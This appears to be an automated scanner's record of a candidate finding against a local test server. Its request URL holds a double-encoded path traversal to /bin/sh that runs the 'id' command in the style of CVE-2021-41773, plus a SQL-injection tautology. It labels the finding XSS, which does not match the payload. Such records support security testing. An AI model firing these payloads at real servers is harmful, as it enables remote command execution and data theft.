# cand-0005-http-127-0-0-1-57752-cgi-bin-252e-252e-252e-252e
- class: XSS
- score: 0.795
- deterministic_evidence_score: 0.35
- surface: http://127.0.0.1:57752/cgi-bin/%252e%252e/%252e%252e/%252e%252e/%252e%252e/bin/sh?q=echo+Content-Type%3A+text%2Fplain%3B+echo%3B+echo+SAGE_CVE41773%3B+id&q=%27+OR+%271%27%3D%271&id=1%27
- parameter: q
- state: discovered

## Summary
XSS candidate from http_request: 1

## Missing Evidence
- none recorded

## Evidence Slices
- [evi-20261019131327-558a29](evidence/01_evi-20261019131327-558a29.json) tool=http_request score=0.35